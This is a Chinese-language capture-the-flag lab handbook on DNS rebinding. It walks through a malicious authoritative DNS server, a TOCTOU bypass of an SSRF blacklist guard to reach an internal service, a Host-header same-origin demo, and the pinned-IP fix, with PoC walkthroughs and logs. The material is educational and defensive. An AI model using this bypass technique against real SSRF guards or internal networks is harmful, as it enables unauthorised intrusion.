# DNS 重绑定练习手册

> 配套靶场：`~/代码库/靶场/dns-rebinding/`（已并入根编排，`./lab.sh up` 一并启动）
> 一键回归：`python3 poc/verify.py`，五个 flag 全拿到才算通过。

---

## 0. 写在前面

这个靶场补的是面经里那句「DNS 重绑定知道吗」。它不是 DNS 隧道（那是 `egress-beacon/`），
也不是 SSRF 的十进制 IP 绕过（那是 `root-404/`）。重绑定的核心只有一句话：

> **同一个域名，第一次解析给你公网 IP 通过校验，第二次解析给你内网 IP 打进去。**

浏览器场景和 SSRF 场景是同一枚硬币的两面：

- 浏览器里：攻击者页面先加载自己服务器，TTL 到期后域名指向 `127.0.0.1`，
  浏览器仍认为同源，JS 就能读内网路由器管理页。
- SSRF 里：服务端先解析一次做黑名单校验，真正发请求时再解析一次 —— 两次之间答案变了。

本靶场用**后者**做主线（因为纯 stdlib 可复现、可抓包、可计数），L4 用 Host 头把
浏览器同源那层也讲清楚。

---

## 1. 原理五句话

1. DNS 记录的 TTL 决定客户端缓存多久。TTL=0 意味着每次用都要重新查。
2. 攻击者控制自己域名的权威服务器，可以让同一个名字每次返回不同 A 记录。
3. 受害者如果「先解析校验、再解析使用」，两次之间就出现 TOCTOU 窗口。
4. 校验看到的是公网地址（合法），真正连接的是内网地址（危险）—— 黑名单被时空错位绕过。
5. 修法不是「黑名单再加一条」，而是**把校验过的 IP 钉住**：校验用哪个 IP，连接就用哪个 IP。

一张时序图（在对话里画过，这里用文字固定下来）：

```
t0  victim 收到 url=http://rebind.lab:19501/flag_l3
t1  gethostbyname("rebind.lab")  → DNS 第 1 次查询 → 1.1.1.1（公网）→ 守卫放行
t2  urllib.urlopen(url)          → DNS 第 2 次查询 → 10.88.5.20（内网）→ 连上 internal
t3  internal 看到 Host: rebind.lab，回 flag
```

---

## 2. 环境

两种方式，选一个（不要同时起，容器名相同会冲突）：

```bash
# 方式 A（推荐）：跟整套靶场一起起
cd ~/代码库/靶场 && ./lab.sh up

# 方式 B：只起本靶场做单独调试
cd ~/代码库/靶场/dns-rebinding && ./up.sh
```

三台机器，一张网 `10.88.5.0/24`：

| 容器 | IP | 角色 |
|---|---|---|
| `dns-rebind-dns` | 10.88.5.53 | 恶意权威 DNS + HTTP 控制口 |
| `dns-rebind-victim` | 10.88.5.10 | 带 SSRF 守卫的 URL 预览服务 |
| `dns-rebind-internal` | 10.88.5.20 | 内网管理后台，不映射宿主 |

宿主侧入口：

- `http://127.0.0.1:19500/` —— victim
- `udp://127.0.0.1:19553` —— 直接查恶意 DNS
- `http://127.0.0.1:19581/state` —— DNS 查询计数 / reset

停环境：`./down.sh`

---

## 3. 逐关实战（纯手工，不用 PoC 脚本）

### L1 —— 直接问 DNS 要 TXT

#### 原理

**这关考什么**：DNS 协议本身，以及「权威服务器想返回什么就返回什么」这个事实。
它不是漏洞利用，是认识重绑定的地基——你得先会手写 DNS 查询，才看得懂后面
守卫被绕过时到底发生了什么。

**机制拆解**：

- DNS 是一问一答的 UDP 协议。请求头固定 12 字节：
  `ID / FLAGS / QDCOUNT / ANCOUNT / NSCOUNT / ARCOUNT`，每个 2 字节。
- 头后面跟 QNAME（域名按 `[长度][字节]` 的 label 格式编码，以 `\x00` 结尾）、
  QTYPE（1=A 问 IPv4，16=TXT 问文本）、QCLASS（1=IN）。
- 目标服务器是攻击者控制的「权威 DNS」，它想给什么答案就给什么答案，
  包括把 flag 藏在 TXT 记录里。
- 关键隔离设计：**TXT 查询不参与 A 记录的切换计数**。
  `dns_server.py` 里 `count = bump(name) if qtype == 1 else 0` ——
  所以这一关随便查多少次，都不会把 L3 需要的「第一次 A 查询」消耗掉。

**代码落点**：`dns/dns_server.py` 的 `answer_for()`（qtype==16 分支返回 TXT flag）
与 `bump()`（只对 qtype==1 计数）。用 Python 手搓而不用 `dig`，是为了让报文结构
可见、换机器也不缺工具。

恶意 DNS 在 `rebind.lab` 的 TXT 记录里放了第一个 flag。用 Python 手搓一个 DNS 查询
（`dig` 未必装了，stdlib 一定有）：

```bash
python3 - <<'PY'
import socket, struct

def enc(name):
    out = b""
    for label in name.split("."):
        raw = label.encode()
        out += bytes([len(raw)]) + raw
    return out + b"\x00"

q = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + enc("rebind.lab") + struct.pack("!HH", 16, 1)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(3)
s.sendto(q, ("127.0.0.1", 19553))
data, _ = s.recvfrom(2048)
print("TXT =", data[data.find(b"FLAG"):].split(b"\x00")[0].decode())
PY
```

实测输出（2026-12-08 重跑）：

```text
TXT = FLAG{dns_l1_txt_ttl0_2026}
```

要点：TXT 查询不消耗 A 记录的切换计数，所以随便查多少次都不会破坏后面的关卡。

### L2 —— 证明守卫真的会拦

#### 原理

**这关考什么**：科学实验里的「对照组」思想，以及守卫规则的具体边界。
任何「绕过」结论都必须先证明「不绕就真的不通」，否则你没法区分
「我打穿了守卫」和「守卫本来就没开」。这一步不是攻击，是建立基准线。

**机制拆解**：

- 守卫逻辑在 `victim/victim.py` 的 `is_blocked()`：把解析出的 IP 用
  `ipaddress.ip_address()` 包装，只要 `is_private` / `is_loopback` /
  `is_reserved` / `is_link_local` 任一为真就拒绝。
- `gethostbyname("127.0.0.1")` 对 **IP 字面量**有特殊行为：
  它直接把字符串转成 IP 返回，**根本不发 DNS 查询**。
  所以这里没有「两次解析切换」的空间——守卫必然看到内网地址，必然 403。
- 这个 403 是 L3 的对照：L3 用域名而不是字面量，才有切换的余地。
  两个请求打的是同一个内网服务，唯一变量是「字面量 vs 域名」。

**代码落点**：`victim/victim.py` 的 `is_blocked()` 和 `guarded_fetch()`
里第一次 `resolve_once()`。记住这个 403 的样子，L3 要拿它来对比。

先做**对照组**。直接给守卫一个内网 IP，它应该拒绝——这一步不能省，否则后面
「绕过成功」没有意义：

```bash
curl -s -w '\nHTTP %{http_code}\n' 'http://127.0.0.1:19500/fetch?url=http%3A%2F%2F127.0.0.1%3A19501%2Fflag_l3'
```

实测输出（2026-12-08，带 `-w` 把状态码打出来）：

```text
{"error": "blocked private address", "checked_ip": "127.0.0.1", "hint": "FLAG{dns_l2_guard_block_2026}"}
HTTP 403
```

返回 403，`error: blocked private address`，`hint` 里是 L2 flag。守卫的规则在
`victim/victim.py` 的 `is_blocked()`：私网 / 回环 / 保留地址全拒。

### L3 —— 重绑定打穿守卫

#### 原理

**这关考什么**：TOCTOU（Time-of-Check to Time-of-Use，检查与使用的时间差）
的经典形态，也是整个靶场的核心。

**机制拆解**：

- 守卫先 `socket.gethostbyname(host)` 解析一次做**检查**（Check），
  通过后才把 URL 交给 `urllib.request.urlopen()`。
- urllib 发请求时会**再解析一次** host（Use）——这就是漏洞窗口。
- 恶意 DNS 让两次答案不同：第 1 次 `1.1.1.1`（公网，过检），
  第 2 次 `10.88.5.20`（内网，实连）。TTL=0 保证客户端不敢缓存第一次答案，
  否则第二次会直接用缓存，切换就不发生。

```
检查阶段：rebind.lab → 1.1.1.1   → 公网，放行
使用阶段：rebind.lab → 10.88.5.20 → 内网，连上 internal
```

- 被检查的和被使用的是**同一个域名、不同的两次解析结果**——
  黑名单看到的是好人，实际连接的是坏人。

**代码落点**：`victim/victim.py` 的 `guarded_fetch()`：
`checked_ip = resolve_once(host)` 是检查，
`urllib.request.urlopen(url)` 内部是第二次解析。
`dns/dns_server.py` 的 `answer_for()` 里 `count == 1` 分支决定切换。
控制口的 `rebind.lab: 2` 计数就是这次时空错位的实证。

```bash
# 先清状态
curl -s http://127.0.0.1:19500/reset

# 一次请求，守卫校验公网 → urllib 二次解析内网 → 拿到 L3
curl -s 'http://127.0.0.1:19500/fetch?url=http%3A%2F%2Frebind.lab%3A19501%2Fflag_l3'
```

返回 200，`checked_ip` 是 `1.1.1.1`（校验看到公网），但 `body` 里是 internal 的 flag。
查计数证明确实解析了两次：

```bash
curl -s http://127.0.0.1:19581/state
```

实测输出（2026-12-08）：

```text
# reset 返回
{"ok": true, "state": {}}

# /fetch 返回，HTTP 200
{"checked_ip": "1.1.1.1", "target": "http://rebind.lab:19501/flag_l3", "host_header": "rebind.lab:19501", "body": "{\"flag\": \"FLAG{dns_l3_toctou_ssrf_2026}\", \"host\": \"rebind.lab\"}"}

# /state 返回 —— 计数 2，确凿证明发生了两次解析
{"rebind.lab": 2}
```

`checked_ip` 是 `1.1.1.1`（守卫看到的公网），`body` 里却是 internal 的 flag —— 时空错位在这里被实测钉死。

### L4 —— Host 头与同源

#### 原理

**这关考什么**：重绑定在**浏览器场景**里为什么危险——同源策略看的是域名，
不是 IP。这是它和「普通 SSRF」最本质的区别。

**机制拆解**：

- L3 已经能连上内网，但 internal 的 `/flag_l4` 多了一道校验：
  `Host` 头必须等于 `rebind.lab`。
- 浏览器判断「是不是同一个站」看的是 **URL 里的域名**，
  不是解析出来的 IP（同源三要素：协议 / 域名 / 端口）。
- 重绑定后域名没变（`rebind.lab`），变的只是它背后的 IP。
  所以浏览器（这里是 urllib 模拟的角色）认为自己在访问原来的站，
  `Host` 头自然还是 `rebind.lab`，并且愿意把响应内容交给攻击者 JS。
- 反过来，攻击者若直接连 IP，`Host` 头就变成 IP——既过不了 internal 的
  校验，浏览器也不会把它当同源，响应读不到。

**代码落点**：`victim/internal.py` 的 `/flag_l4` 分支检查
`self.headers.get("Host")`；`victim/victim.py` 的 `/fetch` 把原始 URL 交给
urllib，`Host` 头自动就是 `rebind.lab`。一句话总结：
**重绑定危险的前提是域名不变而 IP 变**。

internal 的 `/flag_l4` 要求 `Host: rebind.lab`。重绑定后 urllib 用的还是原始域名，
所以 Host 头天然正确：

```bash
curl -s http://127.0.0.1:19500/reset
curl -s -w '\nHTTP %{http_code}\n' 'http://127.0.0.1:19500/fetch?url=http%3A%2F%2Frebind.lab%3A19501%2Fflag_l4'
```

实测输出（2026-12-08）：

```text
{"checked_ip": "1.1.1.1", "target": "http://rebind.lab:19501/flag_l4", "host_header": "rebind.lab:19501", "body": "{\"flag\": \"FLAG{dns_l4_same_origin_2026}\", \"host\": \"rebind.lab\"}"}
HTTP 200
```

`host_header` 字段是 `rebind.lab:19501`，internal 剥掉端口后正好是 `rebind.lab`，同源校验通过。

这一步对应浏览器场景：浏览器认为自己在访问 `rebind.lab`，所以把响应交给
攻击者 JS；换成直接连 IP，Host 头就错了，拿不到 L4。

### L5 —— 修复版为什么失效

#### 原理

**这关考什么**：从防御者视角理解「怎么根治」，以及安全修复的代价。

**机制拆解**：

- 重绑定的根因不是「DNS 会被切」（这是攻击者的能力，你改不了），
  而是「**检查和使用的不是同一个结果**」——这是你自己的代码缺陷。
- 修复关键是**把校验过的 IP 钉住（DNS pinning）**：解析一次得到 IP，
  校验通过后直接用这个 IP 建连，同时用 `Host` 头保留原域名满足服务端要求。
- 第二次 DNS 查询被彻底消除，重绑定没有窗口可用。
- 代价很真实：校验拿到 `1.1.1.1`，那就真的连 `1.1.1.1:19501`，
  连不上内网是应该的。**「连不上」正是修复生效的信号**，
  靶场把它编码成 L5 的 `fix_proof`。
- 这揭示防御的取舍：挡住绕过的同时，那种「靠域名切换才能访问的内网资源」
  本来就不该被允许访问——修复不是「既能绕过又能安全」，是明确边界。

**代码落点**：`victim/victim.py` 的 `/fetch_safe` 分支：

```python
target = f"http://{checked_ip}:{port}{path}"      # 连已校验的 IP
req = urllib.request.Request(target, headers={"Host": host})  # Host 保留域名
```

对比 `/fetch` 分支的 `target = url`（原样交给 urllib 二次解析）——两行代码的
差别就是漏洞与修复的全部。

```bash
curl -s http://127.0.0.1:19500/reset
curl -s -w '\nHTTP %{http_code}\n' 'http://127.0.0.1:19500/fetch_safe?url=http%3A%2F%2Frebind.lab%3A19501%2Fflag_l4'
```

实测输出（2026-12-08）：

```text
{"error": "URLError: <urlopen error [Errno 111] Connection refused>", "checked_ip": "1.1.1.1", "target": "http://1.1.1.1:19501/flag_l4", "fix_proof": "FLAG{dns_l5_pinned_fix_2026}"}
HTTP 502
```

注意 `target` 从 `http://rebind.lab:...` 变成了 `http://1.1.1.1:...` —— 这就是 pin IP 的代码证据。

返回 502：守卫校验用的是 `1.1.1.1`，修复版就真的去连 `1.1.1.1:19501`，
当然连不上。`fix_proof` 里是 L5 flag —— 连不上正是修复生效的证据。

---

## 4. PoC 脚本逐个拆

`poc/` 下两个文件：`_util.py`（工具）、`verify.py`（五关验证）。
按「整体 → 函数 → 变量 → 语法点」的顺序说。

### 4.1 `poc/_util.py` —— 两个底层能力

**脚本整体**：给 verify.py 提供 `dns_query()` 和 `get()`，一个走 UDP，一个走 HTTP。

**`encode_name(name)`**：
把 `rebind.lab` 编成 DNS 的 label 格式。DNS 里域名不是一整串，而是
`[长度][字节][长度][字节]...[0]`。`b"\x00"` 是结束符。

**`skip_name(data, offset)`**：
解析响应时跳过一个域名。遇到 `0xC0` 开头的是压缩指针（长度字段的高两位为 11），
占 2 字节；普通 label 占 `1 + length` 字节。

**`dns_query(name, qtype)`**：
- 变量 `header = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)`
  六个 `H`（unsigned short，网络字节序）：事务 ID、标志位、问题数=1、答案数=0、权威数=0、附加数=0。
  `0x0100` 是 RD 位（期望递归）。
- 变量 `query = header + encode_name(name) + struct.pack("!HH", qtype, 1)`
  QTYPE=1 是 A，16 是 TXT；QCLASS=1 是 IN（互联网）。
- 语法点：`struct.unpack("!HH", data[offset:offset+4])` 从字节串里一次取两个 short。
- 解析答案：`skip_name` 跳过 NAME，然后依次读 TYPE(2) / CLASS(2) / TTL(4) /
  RDLENGTH(2) / RDATA(RDLENGTH)。A 记录的 RDATA 是 4 字节 IP，用 `socket.inet_ntoa()` 转人读格式；
  TXT 是 `[长度][字符串]` 段，循环读。

**`get(path, **params)`**：
`urllib` 的 GET。注意 `build_opener(ProxyHandler({}))` —— 禁用系统代理，
否则容器/机器上的 HTTP_PROXY 会把请求劫走，DNS 根本不会被查询。

### 4.2 `poc/verify.py` —— 五关编排

**脚本整体**：每关开头 `get("/reset")` 清 DNS 计数，然后发请求、断言状态码与 flag。

**`claim(key, got)`**：
对比 `EXPECTED` 字典里的预期 flag，不一致就抛 `AssertionError`。
这是你一贯的「验证脚本要能自证」要求 —— 不是打印出来看着像对了就算。

**L3 那个坑（写在代码的注释里）**：
一开始我在 `/fetch` 之前先手工 `dns_query("rebind.lab")` 做预检，
结果假阴性：那次预检消耗了第 1 次 A 查询，守卫拿到的是内网 IP，直接 403。
改成从 `/state` 控制口读计数来证明「发生了两次解析」。

**L4 的 flag 提取**：
`body["body"]` 是 internal 返回的 JSON **字符串**，所以要先
`split('"flag": "')[1].split('"')[0]` 把里面的 flag 挖出来。
这是两层 JSON 嵌套，直接 `body["flag"]` 是拿不到的。

### 4.3 完整回归日志（2026-12-08 实测）

```bash
cd ~/代码库/靶场/dns-rebinding/poc && python3 verify.py
```

```text
DNS rebinding lab — 5 levels

=== L1 TXT lookup ===
{
  "name": "rebind.lab",
  "qtype": 16,
  "answers": [
    {
      "type": 16,
      "ttl": 0,
      "rdata": "FLAG{dns_l1_txt_ttl0_2026}"
    }
  ],
  "rdata": "FLAG{dns_l1_txt_ttl0_2026}",
  "ttl": 0
}

[PASS] l1: FLAG{dns_l1_txt_ttl0_2026}

=== L2 guard blocks literal private IP ===
{
  "status": 403,
  "error": "blocked private address",
  "checked_ip": "127.0.0.1",
  "hint": "FLAG{dns_l2_guard_block_2026}"
}

[PASS] l2: FLAG{dns_l2_guard_block_2026}

=== L3 rebinding through guard ===
{
  "status": 200,
  "checked_ip": "1.1.1.1",
  "target": "http://rebind.lab:19501/flag_l3",
  "host_header": "rebind.lab:19501",
  "body": "{\"flag\": \"FLAG{dns_l3_toctou_ssrf_2026}\", \"host\": \"rebind.lab\"}"
}

=== L3 DNS query count (proves two resolutions) ===
{
  "before": {},
  "after": {
    "rebind.lab": 2
  }
}

[PASS] l3: FLAG{dns_l3_toctou_ssrf_2026}

=== L4 same-origin via Host header ===
{
  "status": 200,
  "checked_ip": "1.1.1.1",
  "target": "http://rebind.lab:19501/flag_l4",
  "host_header": "rebind.lab:19501",
  "body": "{\"flag\": \"FLAG{dns_l4_same_origin_2026}\", \"host\": \"rebind.lab\"}"
}

[PASS] l4: FLAG{dns_l4_same_origin_2026}

=== L5 pinned-IP fix ===
{
  "status": 502,
  "error": "URLError: <urlopen error [Errno 111] Connection refused>",
  "checked_ip": "1.1.1.1",
  "target": "http://1.1.1.1:19501/flag_l4",
  "fix_proof": "FLAG{dns_l5_pinned_fix_2026}"
}

[PASS] l5: FLAG{dns_l5_pinned_fix_2026}

=== ALL 5 LEVELS PASS ===
```

服务端 DNS 日志也印证了切换（`docker logs dns-rebind-dns`）：

```text
[dns] rebind.lab type=1 #1 -> (1, b'\x01\x01\x01\x01', 0)
[dns] rebind.lab type=28 #0 -> None
[dns] rebind.lab type=1 #2 -> (1, b'\nX\x05\x14', 0)
```

怎么读这段：

- `type=1` 是 A 查询，`#1` / `#2` 是同一次 TOCTOU 里的第 1、2 次解析。
- RDATA 是**原始字节**，`b'\x01\x01\x01\x01'` 就是 `1.1.1.1`；
  `b'\nX\x05\x14'` 是 `0x0a 0x58 0x05 0x14` = `10.88.5.20`。
  日志直接打印 `inet_aton()` 的结果，所以是 bytes 字面量，不是点分十进制。
- 中间那条 `type=28 #0 -> None` 是 AAAA（IPv6）查询，靶场只实现 A 记录，
  返回 NXDOMAIN —— 这是 urllib /glibc 自动发的，不是靶场逻辑，看到了不用慌。
- 末尾的 `0` 是 TTL，确凿为 0。`#1` 和 `#2` 的计数来自控制口里同一个字典。

配套控制口日志（`docker logs dns-rebind-dns | grep '\[http\]'`）：

```text
[http] "GET /reset HTTP/1.1" 200 -
[http] "GET /reset HTTP/1.1" 200 -
[http] "GET /state HTTP/1.1" 200 -
```

---

## 5. 认知纠错（错误结论原文 + 实测反证）

这是本靶场最值得带走的部分。下面三条都是真实踩过的坑。

### 错误 1：用 203.0.113.10 当「公网 IP」

**错误结论原文**：「TEST-NET-3 是文档保留地址，但不在私网段，守卫应该放行。」

**实测反证**：守卫返回 403，`checked_ip` 是 `203.0.113.10`。
原因：`ipaddress.ip_address("203.0.113.10").is_reserved` 返回 `True`，
而守卫的 `is_blocked()` 把 `is_reserved` 也算进拒绝条件。请求根本走不到第二次解析。

**修正**：换成 `1.1.1.1`。教训是「看起来公网」和「被 ipaddress 判为公网」
不是一回事，靶场里选 IP 要拿守卫的规则逐个验。

### 错误 2：先手工查一次 DNS 做预检

**错误结论原文**：「先确认第一次解析是公网 IP，再打守卫，逻辑更严谨。」

**实测反证**：加了预检后 L3 返回 403，DNS 计数是 1，说明守卫拿到的是内网 IP。
预检本身就是第 1 次查询，把切换状态用掉了。

**修正**：删掉预检，用 `/state` 读事后计数。教训是**观察行为本身会改变行为**，
这在有状态的服务里尤其致命。

### 错误 3：以为 DNS 查询头随便拼

**错误结论原文**：「header 里 QDCOUNT 填 1 就够了，其他字段填 0 无所谓。」

**实测反证**：PoC 的第一次版本少写了 ARCOUNT，header 只有 10 字节。
服务端从第 12 字节开始读 QNAME，读到的是名字中间，解析错位，直接超时。

**修正**：`struct.pack("!HHHHHH", ...)` 六个字段一个不能少。
教训是二进制协议里**偏移是硬约束**，少两个字节后面全乱。

---

## 6. 防御对照

| 层面 | 错误做法 | 正确做法 |
|---|---|---|
| DNS | TTL 太长 / 依赖客户端缓存 | 权威侧可切 IP 是攻击者能力，防守方不能指望它 |
| 服务端 SSRF | 只解析一次做校验，发请求时重新解析 | **pin IP**：校验过的 IP 直接用于连接，Host 头保留域名 |
| 浏览器 | 相信同源策略能挡内网访问 | 内网服务要鉴权；DNS pinning / Private Network Access |
| 守卫规则 | 只判断 `is_private` | 同时判 `is_reserved` / `is_loopback` / `is_link_local`，但别指望黑名单穷举 |

`victim/victim.py` 里的 `/fetch` 和 `/fetch_safe` 就是错误/正确两种实现的直接对照，
代码可以逐行比。

---

## 7. 边界与诚实声明

- 这是**靶场验证**，不是真实红队演练。没有真实浏览器、没有真实路由器管理页。
- L4 的「同源」是用 Host 头模拟的，浏览器场景里还有 CORS / Mixed Content 等额外约束，
  本靶场刻意简化。
- 只绑 `127.0.0.1`，仅在本地学习；对未授权目标实操 DNS 重绑定不在本靶场范围。
- DNS 服务器是最小实现：只处理 A / TXT，不处理 CNAME 链、IPv6、EDNS0。
  面试被追问时如实说这是简化。
